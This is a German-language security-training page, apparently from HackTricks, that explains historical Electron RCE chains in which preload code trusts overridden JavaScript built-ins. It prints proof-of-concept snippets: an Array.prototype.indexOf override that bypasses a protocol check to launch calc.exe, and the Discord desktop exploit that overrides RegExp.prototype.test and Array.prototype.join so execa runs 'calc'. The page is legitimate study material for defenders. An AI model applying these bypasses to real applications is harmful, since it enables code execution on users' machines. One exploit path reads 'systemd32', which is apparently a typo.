# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>Electron contextIsolation-RCE über Preload-Code

{{#include ../../banners/hacktricks-training.md}}

Dies sind **historische Angriffsketten** , bei denen der Preload-Code JavaScript-Intrinsics oder privilegierte APIs mit angreifergesteuerten Renderer-Inhalten teilte. Bei aktivierter Kontextisolation befinden sich Preload und Seite normalerweise in getrennten JavaScript-Reichen, sodass Prototypüberschreibungen auf der Seite Preload-Objekte nicht automatisch beeinflussen. Überprüfen Sie die Angriffskette anhand der genauen Electron-/Anwendungsversion und der Bridge-Implementierung.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Beispiel 1

Beispiel aus [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Dieser Code öffnet HTTP(S)-Links mit dem Standardbrowser:

![Electron contextIsolation-RCE über Preload-Code – Beispiel 1: Dieser Code öffnet HTTP(S)-Links mit dem Standardbrowser](<../../images/image (768).png>)

In der betroffenen historischen Anwendung konnte eine Navigation zu einer lokalen Datei wie `file:///C:/Windows/System32/calc.exe` einen Betriebssystem-Startpfad erreichen; `SAFE_PROTOCOLS.indexOf` sollte dies verhindern.

Ein Angreifer konnte daher diesen JS-Code per XSS oder durch beliebige Seitennavigation einschleusen:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Da der Aufruf von `SAFE_PROTOCOLS.indexOf` immer 1337 zurückgibt, kann der Angreifer den Schutz umgehen und den Rechner starten. Abschließender Exploit:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Prüfen Sie die Originalfolien auf weitere Möglichkeiten, Programme ohne eine Berechtigungsabfrage auszuführen.<sup>[[1]](#references)</sup>

Die historische Discord-Angriffskette berücksichtigte auch das Laden von UNC-artigen `file://127.0.0.1/electron/rce.jar` als weiteren potenziellen Ausführungspfad; überprüfen Sie die Erreichbarkeit auf der exakten Windows-/Electron-Version.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Beispiel 2: RCE in der Discord-App

Beispiel aus [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Bei der Überprüfung der Preload-Skripte stellte ich fest, dass Discord die Funktion, mit der einige zugelassene Module über `DiscordNative.nativeModules.requireModule('MODULE-NAME')` aufgerufen werden können, für die Webseite verfügbar macht.\
Hier konnte ich keine Module direkt für RCE verwenden, etwa das Modul _child_process_ , aber ich **fand Code, mit dem sich RCE durch Überschreiben der integrierten JavaScript-Methoden** und Eingreifen in die Ausführung des bereitgestellten Moduls erreichen lässt.

Das Folgende ist der PoC. Ich konnte bestätigen, dass die Anwendung **calc** **gestartet** wird, wenn ich die Funktion **`getGPUDriverVersions` aufrufe** , die im Modul „_discord_utils_“ definiert ist, über die DevTools, während ich **`RegExp.prototype.test` und `Array.prototype.join` überschreibe**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

Die Funktion `getGPUDriverVersions` versucht, das Programm mithilfe der Bibliothek „_execa_“ wie folgt auszuführen:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Normalerweise versucht _execa_ , „_nvidia-smi.exe_“ auszuführen, das in der Variablen `nvidiaSmiPath` angegeben ist. Aufgrund des überschriebenen `RegExp.prototype.test` und `Array.prototype.join` **Das Argument wird durch „**_**calc**_**“ bei der internen Verarbeitung von _execa**_**ersetzt.**

Konkret wird das Argument beeinflusst, indem in den historischen `cross-spawn`-Parserpfaden zur Befehlsauflösung und Argumentverarbeitung eingegriffen wird.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Electron: Ausnutzung der fehlenden Kontextisolation – CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [RCE in der Discord-Desktop-App](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron – Kontextisolierung](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [Parser-Revision von `node-cross-spawn` und die von der Angriffskette verwendeten exakten Pfade (Zeilen 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
